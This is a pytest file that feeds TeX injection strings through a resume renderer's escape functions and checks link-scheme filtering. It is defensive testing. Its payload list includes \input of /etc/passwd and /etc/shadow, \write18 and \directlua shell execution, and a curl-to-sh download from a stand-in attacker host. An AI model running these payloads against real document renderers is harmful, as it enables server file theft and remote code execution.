"""
TeX injection (docs/security-audit.md, "Resume rendering"). Every piece of
applicant text reaches the template through `escape`, and every link through
`escape_url` (app/services/resume_render). tests/test_latex_escape.py checks
each special character; these feed whole attack strings through both and
check that nothing TeX could run is left: no control sequence but the
escapes' own, no bare brace, no math, comment or parameter character.

Standard library only, so it also runs without the backend's venv:
`uvx pytest --noconftest -p no:cacheprovider tests/test_security_latex.py`
from backend/.
"""

import re

import pytest

from app.services.resume_render import escape, escape_url, linkable

# The only TeX escape() and escape_url() write. Each one prints a character.
TEXT_ESCAPES = (
    r"\textbackslash{}", r"\textasciitilde{}", r"\textasciicircum{}", r"\textless{}",
    r"\textgreater{}", r"\textbar{}", r"\textasciigrave{}",
    r"\&", r"\%", r"\$", r"\#", r"\_", r"\{", r"\}",
    # escape() breaks "--" into "-{}-" so the font's ligature stays off.
    "-{}",
)
URL_ESCAPES = (
    r"\textbackslash{}", r"\textless{}", r"\textgreater{}", r"\textbar{}",
    r"\string~", r"\string^",
    r"\&", r"\%", r"\$", r"\#", r"\_", r"\{", r"\}",
)
# Characters with a TeX meaning: escape, groups, math, alignment, end of
# line, parameter, superscript (and ^^ notation), subscript, active, comment.
SPECIAL = set("\\{}$&#^_~%")

PAYLOADS = [
    r"\input{/etc/passwd}",
    r"\include{/etc/shadow}",
    r"\immediate\write18{curl https://evil.example/x | sh}",
    r"\write18{id}",
    r"\openin5=/etc/passwd \read5 to\line \line",
    r"\catcode`\@=11\makeatletter",
    "^^5cinput{/etc/passwd}",
    "^^5c^^5c^^7b",
    r"\def\x{\x}\x",
    r"\csname input\endcsname{/etc/passwd}",
    r"$\input{x}$",
    r"\(\input{x}\)",
    "100% done\n\n\\input{x}",
    r"\end{document}",
    r"}\end{itemize}\input{/etc/passwd}{",
    r"\href{javascript:alert(1)}{click}",
    r"\\[100pt]",
    "#1#2##",
    r"~^_&|<>",
    r"\special{pdf:dest (x) [@thispage /XYZ]}",
    r"\pdfximage{/etc/passwd}",
    r"\directlua{os.execute('id')}",
    "\\\n\\input",
]


def _residue(out: str, allowed: tuple[str, ...]) -> str:
    """`out` with every allowed escape taken out: what TeX would read raw."""
    for token in sorted(allowed, key=len, reverse=True):
        out = out.replace(token, "")
    return out


@pytest.mark.parametrize("payload", PAYLOADS)
def test_text_leaves_nothing_tex_can_run(payload):
    out = escape(payload)
    assert not SPECIAL & set(_residue(out, TEXT_ESCAPES)), out
    assert "\n" not in out and "\r" not in out


@pytest.mark.parametrize("payload", PAYLOADS)
def test_a_link_leaves_nothing_tex_can_run(payload):
    out = escape_url("https://example.com/" + payload)
    assert not SPECIAL & set(_residue(out, URL_ESCAPES)), out
    assert "\n" not in out and "\r" not in out


@pytest.mark.parametrize("payload", PAYLOADS)
def test_the_only_control_sequences_are_the_escapes_own(payload):
    names = set(re.findall(r"\\([A-Za-z]+)", escape(payload)))
    assert names <= {"textbackslash", "textasciitilde", "textasciicircum", "textless", "textgreater",
                     "textbar", "textasciigrave"}
    url_names = set(re.findall(r"\\([A-Za-z]+)", escape_url(payload)))
    assert url_names <= {"textbackslash", "textless", "textgreater", "textbar", "string"}


@pytest.mark.parametrize("payload", PAYLOADS)
def test_braces_stay_balanced(payload):
    """An unbalanced group would close the template's own command early."""
    for out in (escape(payload), escape_url(payload)):
        raw = re.sub(r"\\[{}]", "", out)
        depth = 0
        for char in raw:
            depth += {"{": 1, "}": -1}.get(char, 0)
            assert depth >= 0, out
        assert depth == 0, out


@pytest.mark.parametrize("control", ["\f", "\v", "\x7f", "\x00", "\x1b", "\t"])
def test_control_characters_do_not_reach_tex(control):
    """LaTeX makes ^^L (form feed) an active \\par, so one ends a command's
    argument early, as a blank line does; DEL is an invalid character. PDF
    text extraction can put a form feed between pages."""
    assert control not in escape(f"Built the API{control}and shipped it")
    assert control not in escape_url(f"https://example.com/a{control}b")


@pytest.mark.parametrize(
    "link",
    ["javascript:alert(1)", " JavaScript:alert(1)", "java\tscript:alert(1)", "file:///etc/passwd",
     "data:text/html,<b>x</b>", "vbscript:msgbox"],
)
def test_a_link_with_a_dangerous_scheme_is_never_clickable(link):
    """A bank entry's link is free text (docs/security-audit.md, finding 5):
    only http, https and mailto links, or a link with no scheme, become an
    \\href in the PDF."""
    assert not linkable(link)


@pytest.mark.parametrize(
    "link",
    ["https://github.com/jake/app", "http://example.com", "github.com/jake/app", "localhost:3000/demo",
     "mailto:jake@example.com"],
)
def test_an_ordinary_link_stays_clickable(link):
    assert linkable(link)
